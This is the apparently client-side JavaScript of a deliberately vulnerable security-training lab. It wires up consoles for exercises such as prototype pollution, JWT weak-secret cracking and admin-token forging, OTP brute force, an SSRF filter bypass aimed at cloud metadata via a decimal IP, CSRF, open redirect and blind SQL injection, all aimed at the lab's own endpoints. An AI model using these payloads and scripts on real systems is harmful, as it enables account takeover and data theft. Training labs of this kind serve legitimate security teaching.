        document.getElementById('attacker').onclick = () => fetchPath({}, 'attacker request');
      },
    }),

    'prototype-pollution-node': () => ({
      html: consoleFrame('Settings service', 'Node service · 127.0.0.1:9020',
        note('This Node surface runs outside the Python backend; solve state is verified out-of-band.') +
        '<div class="btn-row"><button class="btn primary" id="pp-pollute">POST /merge payload</button>' +
        '<button class="btn ghost" id="pp-me">GET /me</button>' +
        '<button class="btn ghost" id="pp-reset">Reset</button></div>'),
      wire: () => {
        const call = async (method, path, body) => {
          const r = await relay({ url: 'http://protopollution:9020' + path, method, body });
          showResult(method + ' ' + path, r, { bodyOnly: true, parseJson: true });
        };
        document.getElementById('pp-pollute').onclick = () =>
          call('POST', '/merge', '{"__proto__":{"isAdmin":true}}');
        document.getElementById('pp-me').onclick = () => call('GET', '/me');
        document.getElementById('pp-reset').onclick = () => call('POST', '/reset');
      },
    }),

    'logic-coupon-race': () => ({
      html: consoleFrame('Redeem coupon', 'POST /lab/logic-coupon-race/redeem',
        authBanner(slug) + '<form id="c-form">' +
        field('Coupon code', 'c-code', 'WELCOME10') +
        '<button class="btn primary" type="submit">Fire 8 concurrent redemptions</button></form>' +
        note('The endpoint counts redemptions, sleeps, then inserts. Eight simultaneous requests land inside the window.')),
      wire: () => {
        document.getElementById('c-form').onsubmit = async (e) => {
          e.preventDefault();
          if (!state.token) { toast('Sign in first — see Account.', true); return; }
          const fire = () => request('POST', '/lab/logic-coupon-race/redeem', {
            body: { code: val('c-code') }, token: state.token,
          });
          const results = await Promise.all(Array.from({ length: 8 }, fire));
          const summary = results.map((r) => ({
            status: r.status,
            count: r.data && r.data.redemption_count,
            error: r.data && (r.data.error || r.data.detail),
          }));
          showRaw('8 concurrent redemptions', JSON.stringify(summary, null, 2), true);
        };
      },
    }),

    'insecure-deser-cart': () => ({
      html: consoleFrame('Restore saved cart', 'POST /lab/insecure-deser-cart/load',
        note('The cart is a base64 pickle. Loading a blob is enough to execute it.', 'warn') +
        '<form id="c-form">' +
        textarea('Base64 pickle', 'c-data', '', 5) +
        '<div class="form-actions"><button class="btn ghost" type="button" id="sample">Load a sample cart</button>' +
        '<button class="btn primary" type="submit">Restore cart</button></div></form>'),
      wire: () => {
        document.getElementById('sample').onclick = async () => {
          const r = await request('GET', '/lab/insecure-deser-cart/sample');
          if (r.ok) {
            document.getElementById('c-data').value = r.data.data;
            showResult('sample cart', await request('POST', '/lab/insecure-deser-cart/load', { body: { data: r.data.data } }));
          }
        };
        document.getElementById('c-form').onsubmit = async (e) => {
          e.preventDefault();
          showResult('restore', await request('POST', '/lab/insecure-deser-cart/load', { body: { data: val('c-data') } }));
        };
      },
    }),

    'path-traversal-invoice': () => ({
      html: consoleFrame('Invoice download', 'GET /lab/path-traversal-invoice/download?file=',
        '<form id="c-form">' +
        field('Filename', 'c-file', 'INV-1001.txt', 'text', 'INV-1001.txt') +
        '<button class="btn primary" type="submit">Download invoice</button></form>'),
      wire: () => {
        document.getElementById('c-form').onsubmit = async (e) => {
          e.preventDefault();
          showResult('download', await request('GET',
            '/lab/path-traversal-invoice/download?file=' + encodeURIComponent(val('c-file'))));
        };
      },
    }),

    'open-redirect-sso': () => ({
      html: consoleFrame('SSO return URL', 'GET /lab/open-redirect-sso/login?next=',
        note('The relay shows the raw 302 so you can inspect <code>Location</code> without following it.') +
        '<form id="c-form">' +
        field('next parameter', 'c-next', '/account', 'text', 'https://evil.example/phish') +
        '<div class="form-actions"><button class="btn primary" type="submit">Inspect redirect</button>' +
        '<button class="btn ghost" type="button" id="c-follow">Open link in new tab ↗</button></div></form>'),
      wire: () => {
        const target = () => val('c-next');
        document.getElementById('c-follow').onclick = () =>
          window.open('/lab/open-redirect-sso/login?next=' + encodeURIComponent(target()), '_blank', 'noopener');
        document.getElementById('c-form').onsubmit = async (e) => {
          e.preventDefault();
          const r = await relay({
            url: 'http://proxy/lab/open-redirect-sso/login?next=' + encodeURIComponent(target()),
            method: 'GET',
          });
          const d = r.data || {};
          const h = d.headers || {};
          showRaw('HTTP ' + d.status + ' · Location: ' + (h.location || '(none)'), d.body || '', r.ok);
        };
      },
    }),

    'csrf-email-change': () => ({
      html: consoleFrame('Account email', 'POST /lab/csrf-email-change/change',
        note('The change is sent as a normal HTML form post with the session cookie and no CSRF token.') +
        '<div class="btn-row mb-2"><button class="btn ghost" id="c-signin">1. Sign in (set cookie)</button>' +
        '<button class="btn ghost" id="c-profile">Load profile</button></div>' +
        '<form id="c-form">' + field('New email', 'c-email', 'attacker@evil.test', 'email') +
        '<button class="btn primary" type="submit">Change email without token</button></form>'),
      wire: async () => {
        document.getElementById('c-signin').onclick = async () => {
          showResult('sign in', await request('GET', '/lab/csrf-email-change/login'));
        };
        const load = async () => {
          const r = await request('GET', '/lab/csrf-email-change/profile');
          if (r.ok && r.data && r.data.email) document.getElementById('c-email').value = r.data.email;
          showResult('profile', r);
        };
        document.getElementById('c-profile').onclick = load;
        document.getElementById('c-form').onsubmit = async (e) => {
          e.preventDefault();
          showResult('email change', await request('POST', '/lab/csrf-email-change/change', {
            rawBody: new URLSearchParams({ email: val('c-email') }).toString(),
            headers: { 'Content-Type': 'application/x-www-form-urlencoded' },
          }));
        };
        await load();
      },
    }),

    'clickjacking-frame': () => ({
      html: consoleFrame('Danger-zone widget', 'GET /lab/clickjacking-frame/widget',
        note('The widget below is loaded in a real iframe. The lab marks solved when it sees a framed request.') +
        '<iframe id="c-frame" src="/lab/clickjacking-frame/widget" title="account widget" ' +
        'style="width:100%;height:220px;border:1px solid var(--line);border-radius:12px;background:#fff"></iframe>' +
        '<div class="form-actions mt-2"><button class="btn ghost" type="button" id="c-reload">Reload framed widget</button></div>'),
      wire: () => {
        document.getElementById('c-reload').onclick = () => {
          const frame = document.getElementById('c-frame');
          frame.src = '/lab/clickjacking-frame/widget?t=' + Date.now();
        };
      },
    }),

    'otp-bruteforce': () => ({
      html: consoleFrame('Step-up verification', 'POST /lab/otp-bruteforce/verify',
        '<div class="btn-row mb-2"><button class="btn ghost" id="c-request">1. Request a 3-digit code</button>' +
        '<button class="btn primary" id="c-brute">2. Brute force 100–999</button></div>' +
        '<p class="small muted">The verifier allows unlimited guesses. The console sends a bounded burst of requests.</p>'),
      wire: () => {
        document.getElementById('c-request').onclick = async () => {
          showResult('code requested', await request('POST', '/lab/otp-bruteforce/request'));
        };
        document.getElementById('c-brute').onclick = async () => {
          for (let start = 100; start <= 999; start += 30) {
            const batch = [];
            for (let code = start; code < start + 30 && code <= 999; code += 1) {
              batch.push(request('POST', '/lab/otp-bruteforce/verify', { body: { code: String(code) } }));
            }
            const results = await Promise.all(batch);
            const hit = results.find((r) => r.ok && r.data && r.data.ok);
            showRaw('brute force · tried 100–' + Math.min(start + 29, 999),
              hit ? fmt(hit.data) : 'no hit in this batch…', !hit ? false : true);
            if (hit) return;
          }
        };
      },
    }),

    'jwt-weak-secret': () => ({
      html: consoleFrame('Token lab', 'POST /lab/jwt-weak-secret/token · GET /admin',
        '<form id="c-form">' +
        textarea('Sample / candidate token', 'c-token', '', 4, 'Get a valid customer token, then test candidate secrets offline.') +
        textarea('Secret wordlist (one per line)', 'c-words',
          'night-owl\nsecret\npassword\nchangeme\njwt\nnimbus\nnimbusmart\nadmin\nletmein\nqwerty\n123456\nsupersecret\ns3cr3t', 5) +
        '<div class="form-actions"><button class="btn ghost" type="button" id="c-sample">Get sample token</button>' +
        '<button class="btn primary" type="button" id="c-crack">Crack secret &amp; forge admin</button></div></form>'),
      wire: () => {
        const b64url = (buf) => {
          const bytes = new Uint8Array(buf);
          let text = '';
          bytes.forEach((b) => { text += String.fromCharCode(b); });
          return btoa(text).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
        };
        const b64urlStr = (str) => b64url(new TextEncoder().encode(str));
        const decode = (seg) => {
          const padded = seg.replace(/-/g, '+').replace(/_/g, '/') + '='.repeat((4 - (seg.length % 4)) % 4);
          return atob(padded);
        };
        const getSample = async () => {
          const r = await request('POST', '/lab/jwt-weak-secret/token', { body: { username: 'alice' } });
          if (r.ok) document.getElementById('c-token').value = r.data.token;
          return r;
        };
        document.getElementById('c-sample').onclick = async () => {
          showResult('sample token', await getSample());
        };
        document.getElementById('c-crack').onclick = async () => {
          let token = val('c-token').trim();
          if (!token) {
            const r = await getSample();
            token = (r.data && r.data.token) || '';
          }
          const parts = token.split('.');
          if (parts.length !== 3) { toast('Get a valid sample token first.', true); return; }
          const header = JSON.parse(decode(parts[0]));
          const payload = JSON.parse(decode(parts[1]));
          const candidates = val('c-words').split(/[\s,]+/).filter(Boolean);
          showRaw('cracking…', 'Testing ' + candidates.length + ' candidate secrets offline…', true);
          for (const secret of candidates) {
            const key = await crypto.subtle.importKey(
              'raw', new TextEncoder().encode(secret),
              { name: 'HMAC', hash: 'SHA-256' }, false, ['sign']);
            const sig = await crypto.subtle.sign(
              'HMAC', key, new TextEncoder().encode(parts[0] + '.' + parts[1]));
            if (b64url(sig) === parts[2]) {
              const forgedHeader = b64urlStr(JSON.stringify(header));
              const forgedPayload = b64urlStr(JSON.stringify({ sub: 'attacker', role: 'admin' }));
              const data = forgedHeader + '.' + forgedPayload;
              const forgedSig = b64url(await crypto.subtle.sign(
                'HMAC', key, new TextEncoder().encode(data)));
              const admin = await request('GET', '/lab/jwt-weak-secret/admin', {
                headers: { Authorization: 'Bearer ' + data + '.' + forgedSig },
              });
              showRaw('secret recovered: ' + secret, JSON.stringify(admin.data, null, 2), admin.ok);
              return;
            }
          }
          showRaw('no candidate matched', 'Add guesses to the wordlist and retry.', false);
        };
      },
    }),

    'api-version-bypass': () => ({
      html: consoleFrame('Customer API', 'GET /lab/api-version-bypass/v1|v2/users',
        note('v1 is the documented endpoint. The old mobile build still calls v2.') +
        '<div class="btn-row"><button class="btn ghost" id="c-v1">Call v1 (current token)</button>' +
        '<button class="btn primary" id="c-v2">Call v2 (legacy, no token)</button></div>'),
      wire: () => {
        document.getElementById('c-v1').onclick = async () => {
          showResult('v1 users', await request('GET', '/lab/api-version-bypass/v1/users', { token: state.token }));
        };
        document.getElementById('c-v2').onclick = async () => {
          showResult('v2 users', await request('GET', '/lab/api-version-bypass/v2/users'));
        };
      },
    }),

    'price-manipulation-checkout': () => ({
      html: consoleFrame('Checkout', 'POST /lab/price-manipulation-checkout/checkout',
        '<div class="console-note" id="c-catalog">Loading catalogue…</div>' +
        '<form id="c-form"><div class="form-row">' +
        field('Quantity', 'c-qty', '1', 'number') +
        field('Unit price (cents)', 'c-unit', '7999', 'number', '7999') +
        '</div><button class="btn primary" type="submit">Place order</button></form>'),
      wire: async () => {
        const cart = await request('GET', '/lab/price-manipulation-checkout/cart');
        const p = cart.data && cart.data.products && cart.data.products[0];
        if (p) {
          document.getElementById('c-unit').value = p.price_cents;
          document.getElementById('c-catalog').innerHTML =
            'Catalogue price for <b>' + esc(p.name) + '</b>: <b>' + money(p.price_cents) + '</b>. ' +
            'The checkout also accepts a client-supplied unit price.';
        }
        document.getElementById('c-form').onsubmit = async (e) => {
          e.preventDefault();
          showResult('checkout', await request('POST', '/lab/price-manipulation-checkout/checkout', {
            body: {
              product_id: p ? p.id : 1,
              quantity: Number(val('c-qty')),
              unit_price_cents: Number(val('c-unit')),
            },
          }));
        };
      },
    }),

    'ssrf-filter-bypass': () => ({
      html: consoleFrame('URL fetcher (filtered)', 'POST /lab/ssrf-filter-bypass/fetch',
        note('The filter rejects the literal string <code>169.254.169.254</code>.') +
        '<form id="c-form">' + field('URL', 'c-url', '', 'text', 'http://2852039166/latest/meta-data/') +
        '<button class="btn primary" type="submit">Fetch URL</button></form>'),
      wire: () => {
        document.getElementById('c-form').onsubmit = async (e) => {
          e.preventDefault();
          showResult('fetch', await request('POST', '/lab/ssrf-filter-bypass/fetch', { body: { url: val('c-url') } }));
        };
      },
    }),

    'graphql-mutation-authz': () => ({
      html: consoleFrame('GraphQL mutations', 'POST /lab/graphql-mutation-authz/graphql',
        '<form id="c-form">' +
        textarea('Operation', 'c-query',
          'mutation {\n  updateRole(id: 2, role: "admin") {\n    id\n    username\n    role\n  }\n}', 8) +
        '<div class="form-actions"><button class="btn ghost" type="button" id="c-list">List users</button>' +
        '<button class="btn primary" type="submit">Run operation</button></div></form>'),
      wire: () => {
        document.getElementById('c-list').onclick = () => {
          document.getElementById('c-query').value = '{\n  users {\n    id\n    username\n    role\n  }\n}';
        };
        document.getElementById('c-form').onsubmit = async (e) => {
          e.preventDefault();
          showResult('graphql', await request('POST', '/lab/graphql-mutation-authz/graphql', {
            body: { query: val('c-query') },
          }));
        };
      },
    }),

    'blind-sqli-extraction': () => ({
      html: consoleFrame('Username availability', 'GET /lab/blind-sqli-extraction/check',
        note('Only <code>{"exists": true|false}</code> is returned. Use it as a boolean oracle, then submit the flag.') +
        '<form id="c-form">' + field('username', 'c-user', 'alice') +
        '<button class="btn primary" type="submit">Check oracle</button></form>' +
        '<div class="sep"></div><form id="c-flag-form">' +
        field('Extracted flag', 'c-flag', '', 'text', 'FLAG{…}') +
        '<button class="btn primary" type="submit">Submit flag</button></form>'),
      wire: () => {
        document.getElementById('c-form').onsubmit = async (e) => {
          e.preventDefault();
          showResult('oracle', await request('GET',
            '/lab/blind-sqli-extraction/check?username=' + encodeURIComponent(val('c-user'))));
        };
        document.getElementById('c-flag-form').onsubmit = async (e) => {
          e.preventDefault();
          showResult('submit', await request('POST', '/lab/blind-sqli-extraction/submit', {
            body: { flag: val('c-flag') },
          }));
        };
      },
    }),

    'weak-reset-token': () => ({
      html: consoleFrame('Password reset', 'POST /lab/weak-reset-token/request|reset',
        note('Request a token for your own account and inspect it. The reset form is below.') +
        '<form id="c-form">' + field('Account', 'c-user', 'alice') +
        '<button class="btn ghost" type="submit">Request reset token</button></form>' +
        '<div class="sep"></div><form id="c-reset-form">' +
        '<div class="form-row">' + field('Account', 'c-ruser', 'alice') +
        field('New password', 'c-pass', 'NewPass-12345', 'text') + '</div>' +
        field('Token', 'c-token', '', 'text', 'base64url reset token') +
        '<button class="btn primary" type="submit">Use token</button></form>'),
      wire: () => {
        document.getElementById('c-form').onsubmit = async (e) => {
          e.preventDefault();
          const r = await request('POST', '/lab/weak-reset-token/request', { body: { username: val('c-user') } });
          if (r.ok && r.data && r.data.token) {
            document.getElementById('c-token').value = r.data.token;
            document.getElementById('c-ruser').value = val('c-user');
          }
          showResult('token issued', r);
        };
        document.getElementById('c-reset-form').onsubmit = async (e) => {
          e.preventDefault();
          showResult('reset', await request('POST', '/lab/weak-reset-token/reset', {
            body: { username: val('c-ruser'), token: val('c-token'), new_password: val('c-pass') },
          }));
        };
      },
    }),
  };

  if (!consoles[slug]) {
    panel.innerHTML = consoleFrame('Lab surface', lab.entrypoints[0] || '',
      '<p class="muted">This lab does not have a bespoke console yet. Use the endpoints listed in the brief, ' +
      'or the OpenAPI docs.</p>');
    return;
  }

  const built = consoles[slug]();
  panel.innerHTML = built.html;
  built.wire();
}

/* ------------------------------------------------------------------- route -- */
function parseHash() {
  const raw = (location.hash || '#/shop').replace(/^#\/?/, '');
  const [pathPart, queryPart] = raw.split('?');
  return {
    parts: pathPart.split('/').filter(Boolean),
    params: new URLSearchParams(queryPart || ''),
  };
}

async function route() {
  clearInterval(state.poll);
  updateChrome();
  const { parts, params } = parseHash();
  try {
    if (parts[0] === 'labs') { await viewLabs(); }
    else if (parts[0] === 'lab' && parts[1]) { await viewLab(decodeURIComponent(parts[1]), params); }
    else if (parts[0] === 'account') { await viewAccount(); }
    else { await viewShop(); }
  } catch (err) {
    appEl.innerHTML = '<div class="page-head"><h1>Something went wrong</h1>' +
      '<p class="muted">' + esc(err.message || err) + '</p></div>' +
      '<button class="btn" onclick="location.reload()">Reload</button>';
  }
  updateChrome();
}

window.addEventListener('hashchange', route);
window.addEventListener('DOMContentLoaded', route);
